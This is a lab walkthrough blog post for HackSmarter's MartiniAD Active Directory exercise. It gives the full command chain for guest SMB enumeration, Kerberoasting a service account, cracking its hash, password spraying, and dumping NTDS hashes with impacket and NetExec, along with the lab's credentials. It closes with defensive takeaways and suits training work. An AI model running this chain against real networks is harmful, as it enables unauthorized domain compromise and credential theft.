---
layout: post
title: 'MartiniAD - HackSmarter Walkthrough'
date: 2026-12-14 15:07:00 +0000
categories: [cybersecurity]
tags:
  - writeup
  - hacksmarter
  - active-directory
  - penetration-testing
description: "Lab link: https://www.hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b | A full walkthrough of HackSmarter's MartiniAD (DRY.MARTINI.BARS): null session enumeration, a leaky notes share, Kerberoasting, credential reuse, and NTDS extraction all the way to domain compromise."
image: "![bb1ae9af808f1552c0ebcfe4e5be674489874199a8ace8590ecf598ff8305c9e](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/bb1ae9af808f1552c0ebcfe4e5be674489874199a8ace8590ecf598ff8305c9e.png)"
---

---

Lab link: <https://www.hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b>

![bb1ae9af808f1552c0ebcfe4e5be674489874199a8ace8590ecf598ff8305c9e](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/bb1ae9af808f1552c0ebcfe4e5be674489874199a8ace8590ecf598ff8305c9e.png)

### Introduction

MartiniAD is an easy-rated Active Directory lab from HackSmarter, authored by Ross Keddy. The scenario is an internal black box pentest against a branch office of the fictional "Martini Bars" company, built around a single domain controller, `DC01.DRY.MARTINI.BARS`. We start with VPN access and no credentials, and the objective is to recover the domain's secrets (including the KRBTGT NT hash).

The path to domain compromise runs through a classic chain: anonymous and guest SMB access leaks a set of credentials, those credentials open the door to Kerberoasting, the cracked service password is reused across accounts, and a misconfigured ACL finally lets us dump the NTDS database and log in as the domain Administrator.

We start by setting up a working directory and exporting the target IP so the rest of the commands stay clean.

```bash
mkdir martiniad
cd martiniad
export target=10.0.19.23
```



![f148633f91cf17c3216ec419b56845f17f8058bdf981a048cad6fa20c078e060](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/f148633f91cf17c3216ec419b56845f17f8058bdf981a048cad6fa20c078e060.png)  


### Reconnaissance

A standard Nmap scan with default scripts and version detection maps out the services.

```bash
nmap -sC -sV -oA martiniad $target
```

![d30323829431be5c557aa14e495b8d9c1982307e6b2926548eea5af2c20e5e56](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/d30323829431be5c557aa14e495b8d9c1982307e6b2926548eea5af2c20e5e56.png)  
![fa5cdb14f5a11c6a1b000ae7f1988ec643efdd3859be3448e06c9e1e9384fba5](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/fa5cdb14f5a11c6a1b000ae7f1988ec643efdd3859be3448e06c9e1e9384fba5.png)  


The open ports paint an unmistakable Active Directory picture:

- **53 (DNS)**, **88 (Kerberos)**, **389 / 3268 (LDAP)**, **464 (kpasswd)**: core domain services.
- **135 / 139 / 445 (RPC and SMB)**: enumeration and lateral movement surface.
- **3389 (RDP)** and **5985 (WinRM)**: two potential interactive footholds.

The scan confirms the host is `DC01`, the domain is `DRY.MARTINI.BARS`, and the OS is Windows Server 2025 (build 26100). SMB signing is enabled but not required, which is worth noting for later.

Before enumerating, we add the host and domain names to `/etc/hosts` so Kerberos and LDAP name resolution behave.

```bash
echo "$target DRY.MARTINI.BARS DC01.DRY.MARTINI.BARS DC01" | sudo tee -a /etc/hosts
```
![10b89e3d013c4c81aa97ba15095f1e70501ec5326f05655f714fc58d780806ec](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/10b89e3d013c4c81aa97ba15095f1e70501ec5326f05655f714fc58d780806ec.png)  


### SMB Enumeration

First we try a true anonymous (null) session with NetExec. The server accepts the null authentication, but the share listing comes back empty for an unauthenticated user.

```bash
nxc smb $target -u '' -p ''
nxc smb $target -u '' -p '' --shares
```

![7515374422c50575edcb09c462e47a4290a2fd551d2b130f25ade0d6a5d4298d](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/7515374422c50575edcb09c462e47a4290a2fd551d2b130f25ade0d6a5d4298d.png)  


Anonymous gives us nothing, so we fall back to the `guest` account. Guest is often left enabled on AD boxes, and here it pays off: we get **READ** on `IPC$` and, more interestingly, **READ,WRITE** on a non-default share called `notes`.

```bash
nxc smb $target -u 'guest' -p '' --shares
```

![7869b637838249e973018bb7cd33dcd9b85586a66397310ffa152cab025b5ee2](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/7869b637838249e973018bb7cd33dcd9b85586a66397310ffa152cab025b5ee2.png)  


### Looting the Notes Share

We connect to the `notes` share as guest and pull down the single file sitting in it.

```bash
smbclient //10.0.19.23/notes -U 'guest%'
smb: \> ls
smb: \> get notes.txt
```

![610d578f99eac485fcc618f6eab28804e0cdf83d577b20464d00fab2faef4f38](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/610d578f99eac485fcc618f6eab28804e0cdf83d577b20464d00fab2faef4f38.png)  


Reading the file reveals a to-do list and, below it, a set of credentials left in plaintext.

```bash
cat notes.txt
```

![8f2b84cfeb6baef96d307eb8133a85b2dc02c456b880a26f08d2208353445306](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/8f2b84cfeb6baef96d307eb8133a85b2dc02c456b880a26f08d2208353445306.png)  


The note hands us `mprice` with a password matching the pattern `*martini*`. That is our first real foothold into the domain.

### Validating Credentials and Enumerating Users

With a valid domain account we can enumerate the user list over SMB.

```bash
nxc smb $target -u 'mprice' -p '*martini*' --users
```

![263e82944a91c2f1bb6e9711233edefe8b2bbc59aa7700b4c4ce814e4f033b8d](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/263e82944a91c2f1bb6e9711233edefe8b2bbc59aa7700b4c4ce814e4f033b8d.png)  


Alongside the built-in accounts we find three interesting ones: `mprice`, `athena.t0`, and the service account `ATHENA_SVC`. We save the useful names to a list for later spraying.

```text
Administrator
mprice
athena.t0
ATHENA_SVC
```

![01e1113608697f90d6510948114bb4c3c61b2a66b352e30bf5fe6d3a72ef11f9](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/01e1113608697f90d6510948114bb4c3c61b2a66b352e30bf5fe6d3a72ef11f9.png)  


### Mapping the Domain with BloodHound

To understand the attack paths, we collect BloodHound data remotely using bloodyAD with the `mprice` credentials.

```bash
bloodyad -d dry.martini.bars -i $target -u 'mprice' -p '*martini*' get bloodhound
```

![f04ca2a1ec29a5791c46f8cff60a723281f1b5dbf257d7d0a8aea3df78d5e5c8](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/f04ca2a1ec29a5791c46f8cff60a723281f1b5dbf257d7d0a8aea3df78d5e5c8.png)  


After ingesting the data we mark `mprice` as owned and start reviewing the graph. The `ATHENA_SVC` account stands out because it carries a Service Principal Name, which makes it a Kerberoasting target.

![2fceb91e3f74c64efccbc174c78a0f104fce1ca4e61a98596f6efc06550d2661](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/2fceb91e3f74c64efccbc174c78a0f104fce1ca4e61a98596f6efc06550d2661.png)  

![88280662f84144cf6738220127718265c5415dd27b786adb0190fdcedd68c77b](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/88280662f84144cf6738220127718265c5415dd27b786adb0190fdcedd68c77b.png)  

### Kerberoasting ATHENA_SVC

Any authenticated domain user can request a service ticket for an account with an SPN. We request the ticket for the kerberoastable account and save the resulting hash.

```bash
impacket-GetUserSPNs -dc-ip 10.0.19.23 'dry.martini.bars/mprice:*martini*' -request
```

![4f2e307ce437d6ac32a1885bae96ac70b21f438b12be41f20e80e741d471b672](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/4f2e307ce437d6ac32a1885bae96ac70b21f438b12be41f20e80e741d471b672.png)  


We feed the TGS-REP hash into Hashcat with mode 13100 and the rockyou wordlist.

```bash
hashcat -m 13100 hashes.txt rockyou.txt
```

![0aedffb1efeb06037bad5a18daa278bd42fdae9ddef39774a64390c0457340c9](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/0aedffb1efeb06037bad5a18daa278bd42fdae9ddef39774a64390c0457340c9.png)  


The crack lands quickly, giving us `ATHENA_SVC:1dirtymartini`.

### Foothold via WinRM

Service accounts frequently have remote management rights. We check WinRM access with NetExec, which returns a `Pwn3d!` flag.

```bash
nxc winrm $target -u 'ATHENA_SVC' -p '1dirtymartini'
```

![3c4917e12acdbb004234db4b8be4582cb2385505317fe0bfd6ee986079e4c15c](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/3c4917e12acdbb004234db4b8be4582cb2385505317fe0bfd6ee986079e4c15c.png)  


With that confirmed we drop into an interactive shell using Evil-WinRM.

```bash
evil-winrm -i $target -u 'ATHENA_SVC' -p '1dirtymartini'
```

![417502dd73f014ad559490e464950c668e662679e29acf29367654fc7781c31c](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/417502dd73f014ad559490e464950c668e662679e29acf29367654fc7781c31c.png)  


Checking our token shows `SeMachineAccountPrivilege`, `SeChangeNotifyPrivilege`, and `SeIncreaseWorkingSetPrivilege`. Nothing that grants an instant escalation, so we keep enumerating.

```bash
whoami /all
```

![85012a9df9b07f399d54caa83f666266b47ef8935b80203188f2449f06f731a2](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/85012a9df9b07f399d54caa83f666266b47ef8935b80203188f2449f06f731a2.png)  


### Credential Reuse and Lateral Movement

Reused passwords are a recurring theme in AD. We spray the cracked service password across our user list.

```bash
nxc smb $target -u users.txt -p '1dirtymartini' --continue-on-success
```

![aaae91fb22e1de2d9c5f9092bbcaeb82dc97da03008a48f3ce1dc7046d93f7e5](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/aaae91fb22e1de2d9c5f9092bbcaeb82dc97da03008a48f3ce1dc7046d93f7e5.png)  


The password is reused: `athena.t0:1dirtymartini` validates and comes back `Pwn3d!` as well. We confirm this account can reach RDP.

```bash
nxc rdp $target -u athena.t0 -p '1dirtymartini'
```

![60e3d8fb4e0acbf193e3c21cf3706bd557057636049117d06283d622aecfa3cf](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/60e3d8fb4e0acbf193e3c21cf3706bd557057636049117d06283d622aecfa3cf.png)  


Then we connect a graphical session with FreeRDP, mounting a local folder as a share for convenience.

```bash
xfreerdp3 /v:$target /u:athena.t0 /p:'1dirtymartini' /cert:ignore +clipboard /dynamic-resolution /drive:.,share /scale:140 /scale-desktop:150
```

![c63b2e40b5f867d78158a5141fd014bf7fcef921a1cf9e752828f8ff81e497e5](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/c63b2e40b5f867d78158a5141fd014bf7fcef921a1cf9e752828f8ff81e497e5.png)  


### The Privilege Escalation Path

Back in BloodHound, we set `athena.t0` as the start node and target the domain Administrator. The graph shows `ATHENA.T0` holding `AllExtendedRights` over the `ADMINISTRATOR` object (by way of the Domain Admins group ACL). That permission is equivalent to a ForceChangePassword edge, and it also opens the door to dumping secrets directly.

![e5a9f32f875da86420d7997e368201e5aa6453b3dd2b89631680f5119986dc63](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/e5a9f32f875da86420d7997e368201e5aa6453b3dd2b89631680f5119986dc63.png)  

### Dumping Secrets and the NTDS Database

Using the `athena.t0` credentials, we run secretsdump to pull the local SAM, LSA secrets, and cached material from the domain controller.

```bash
secretsdump.py dry.martini.bars/'athena.t0':'1dirtymartini'@$target
```

![794d0a559645f013c2387e51eb53a88d3acaadf6248db93f223b8b7cee5e3de8](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/794d0a559645f013c2387e51eb53a88d3acaadf6248db93f223b8b7cee5e3de8.png)  
![988e1965ff6b9921215f07d155421bb2b3cc5afc9e7e1aa31ffb5ffbcadf4e4b](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/988e1965ff6b9921215f07d155421bb2b3cc5afc9e7e1aa31ffb5ffbcadf4e4b.png)  


To grab the full domain hash set we ask NetExec to dump NTDS.dit directly.

```bash
nxc smb $target -u athena.t0 -p '1dirtymartini' --ntds
```

![376f3b06aa3b5d2924b7d91080673f72a29a4fd0e1d5cb4ec815f4cd60a9de2b](https://raw.githubusercontent.com/Hemantha-krishna/ctf-images/main/posts/%24%7Bmdname%7D/376f3b06aa3b5d2924b7d91080673f72a29a4fd0e1d5cb4ec815f4cd60a9de2b.png)  


This returns the NT hashes for every principal in the domain, including the domain `Administrator` and `krbtgt`. The `krbtgt` NT hash visible in this dump is the lab's objective, and with the Administrator hash in hand we have effectively compromised the domain.

### Key Takeaways

Martinad is a reminder of how a chain of small misconfigs compounds into full domain compromise:

- **Guest and anonymous SMB access** should be disabled; a writable `notes` share leaked the first set of credentials.
- **Credentials in plaintext files** inside shares are a gift to any attacker who gets even low-privileged access.
- **Kerberoasting** remains effective whenever a service account uses a weak, crackable password.
- **Password reuse** across accounts turned one cracked hash into lateral movement.
- **Overly broad ACLs** (`AllExtendedRights` over a privileged object) provided the final step to NTDS extraction and Domain Admin.
